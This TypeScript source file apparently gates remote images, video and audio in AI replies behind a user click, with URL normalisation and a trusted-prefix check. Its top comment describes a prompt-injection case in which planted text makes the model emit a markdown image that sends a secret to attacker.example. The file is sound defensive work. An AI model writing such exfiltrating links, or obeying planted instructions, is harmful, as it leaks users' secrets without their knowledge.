import { useStore } from '@nanostores/react'
import { atom } from 'nanostores'

/**
 * ApexNodes hc-1358: a reply must not make the app reach out to a web address on its own.
 *
 * A reply is model output, and the model reads web pages, files and tool results that anyone
 * can write. A planted instruction can make it write `![x](https://attacker.example/p?d=<secret>)`:
 * if the renderer then loads that address with no click, the secret has left the machine and the
 * user saw nothing. So a remote image, video or audio file in a reply shows a placeholder until the
 * user clicks to load it. Our own media server is the one exception: it only serves files our
 * tools made, and every address under it is ours.
 *
 * The same list lives in the gateway seam that turns reply images into IM attachments
 * (`apex_overlay/remote_image_policy.py`); a test keeps the two equal.
 */
export const TRUSTED_REMOTE_MEDIA_PREFIXES: readonly string[] = ['https://apex-nodes.com/api/v1/media/']

// `https:host/x` (no slashes) and `//host/x` both resolve to a remote address in the
// renderer, and so does a backslash form the URL parser reads as a slash.
const REMOTE_RE = /^\s*(?:https?:|[/\\]{2})/i

function parseRemote(value: string): null | URL {
  try {
    return new URL(value.trim(), 'https://invalid.invalid/')
  } catch {
    return null
  }
}

// The browser reads an address the WHATWG URL way: leading and trailing C0 controls and spaces
// go, and so does every tab and newline, before the scheme is read. A JSON `\u0001` or an HTML
// `&#1;` can put one in front of `https:`, so the checks here read the address the same way.
function asParsed(value: string): string {
  const text = value.replace(/[\t\n\r]/g, '')
  let start = 0
  let end = text.length

  while (start < end && text.charCodeAt(start) <= 0x20) {
    start += 1
  }

  while (end > start && text.charCodeAt(end - 1) <= 0x20) {
    end -= 1
  }

  return text.slice(start, end)
}

/** True when `value` names a resource on another machine (http/https, either spelling). */
export function isRemoteMediaSrc(value: string): boolean {
  return REMOTE_RE.test(asParsed(value))
}

/** True for an address under one of our own media prefixes, after URL normalisation. */
export function isTrustedRemoteMediaUrl(value: string): boolean {
  if (!isRemoteMediaSrc(value)) {
    return false
  }

  const url = parseRemote(value)

  // A protocol-relative `//host/…` takes the page's own scheme, which is not https here.
  if (!/^\s*https:/i.test(asParsed(value)) || !url || url.protocol !== 'https:' || url.username || url.password || url.port) {
    return false
  }

  return TRUSTED_REMOTE_MEDIA_PREFIXES.some(prefix => {
    const trusted = new URL(prefix)

    // hostname, not host: host carries the port, which the check above already refuses.
    return url.hostname === trusted.hostname && url.pathname.startsWith(trusted.pathname)
  })
}

/** The host a placeholder names, so the user sees who would receive the request. */
export function remoteMediaHost(value: string): string {
  return parseRemote(value)?.host || value.trim()
}

// Consent lasts for this run of the app and covers one exact address: another address on the
// same host asks again, because the address itself is what can carry the data.
const $allowedRemoteMedia = atom<ReadonlySet<string>>(new Set())

/** Allows one address, or a set of them (a gallery asks once for all its photos). */
export function allowRemoteMedia(values: readonly string[] | string): void {
  const next = new Set($allowedRemoteMedia.get())

  for (const value of typeof values === 'string' ? [values] : values) {
    next.add(value.trim())
  }

  $allowedRemoteMedia.set(next)
}

/** False while any of `values` is a remote address the user has not clicked to load. */
export function useRemoteMediaAllowed(values: readonly string[] | string): boolean {
  const allowed = useStore($allowedRemoteMedia)

  return (typeof values === 'string' ? [values] : values).every(
    value => !isRemoteMediaSrc(value) || isTrustedRemoteMediaUrl(value) || allowed.has(value.trim())
  )
}

export function __resetRemoteMediaConsentForTest(): void {
  $allowedRemoteMedia.set(new Set())
}
